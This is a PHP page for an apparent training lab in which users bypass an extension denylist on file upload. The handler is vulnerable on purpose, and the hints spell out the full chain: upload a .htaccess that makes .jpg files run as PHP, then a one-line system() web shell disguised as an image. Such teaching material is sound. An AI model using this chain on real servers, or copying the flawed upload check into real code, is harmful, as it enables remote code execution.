<?php
require __DIR__.'/../lib.php';
$slug  = 'htaccess';
$store = lab_store(__DIR__);                 // /u_htaccess/store  (AllowOverride All here)
$msg   = '';

// --- upload handler: blacklist of SCRIPT extensions. It stops .php/.phtml/etc,
// but it happily accepts config files and plain images. The store dir honours
// per-directory Apache config (.htaccess). ------------------------------------------
$BLOCK = ['php','php3','php4','php5','php6','php7','php8','phps','pht','phtml','phtm','phar','pgif','inc','asp','aspx','jsp','jspx','cgi','pl'];
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['asset'])) {
    $name = basename($_FILES['asset']['name']);
    $ext  = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if (in_array($ext, $BLOCK, true)) {
        $msg = reject_panel("Blocked: .$ext scripts can't be hosted here. Static assets only.");
    } elseif ($name === '' || $_FILES['asset']['error'] !== UPLOAD_ERR_OK) {
        $msg = reject_panel('Upload failed — choose an asset.');
    } else {
        $dest = $store.'/'.$name;
        move_uploaded_file($_FILES['asset']['tmp_name'], $dest);
        $msg = stored_panel('/u_htaccess/store/'.rawurlencode($name), 'Asset published to your site.');
    }
}

$css = ':root{--accent:#fb7185;--accent-d:#c2415a}';
doc_open('HostBay', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 150" width="100%" height="150" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="150" fill="#24101680"/>
      <rect width="1040" height="150" fill="#200d12"/>
      <?php for($i=0;$i<5;$i++){ $x=40+$i*200; ?>
      <g>
        <rect x="<?=$x?>" y="30" width="168" height="92" rx="8" fill="#2b1118" stroke="#c2415a"/>
        <rect x="<?=$x?>" y="30" width="168" height="20" rx="8" fill="#361520"/>
        <circle cx="<?=$x+14?>" cy="40" r="3.5" fill="#fb7185"/><circle cx="<?=$x+26?>" cy="40" r="3.5" fill="#6b2531"/><circle cx="<?=$x+38?>" cy="40" r="3.5" fill="#6b2531"/>
        <rect x="<?=$x+14?>" y="62" width="80" height="8" rx="3" fill="#3d1a24"/>
        <rect x="<?=$x+14?>" y="78" width="140" height="6" rx="3" fill="#301319"/>
        <rect x="<?=$x+14?>" y="90" width="120" height="6" rx="3" fill="#301319"/>
        <rect x="<?=$x+14?>" y="102" width="60" height="6" rx="3" fill="#301319"/>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">🌐</div>
      <div><h1>HostBay</h1><div class="tagline">static site hosting · upload your assets</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('Scripts are blocked, but you decide how the server treats other files in your folder. Get code execution and read <code>/flags/htaccess.flag</code>.')?>

    <form class="uform" method="post" enctype="multipart/form-data">
      <input type="file" name="asset" required>
      <button class="btn">Publish asset</button>
    </form>
    <?=$msg?>

    <?=hints_block([
      'The denylist is about script <em>extensions</em>. It doesn\'t stop you uploading Apache configuration or a plain image.',
      'Apache reads a per-directory <code>.htaccess</code>. <code>AddType application/x-httpd-php .jpg</code> makes every <code>.jpg</code> in that folder run as PHP.',
      'Upload a <code>.htaccess</code> with that line, then upload <code>shell.jpg</code> whose body is <code>&lt;?php system($_GET["cmd"]); ?&gt;</code>. Request <code>/u_htaccess/store/shell.jpg?cmd=cat /flags/htaccess.flag</code>.',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
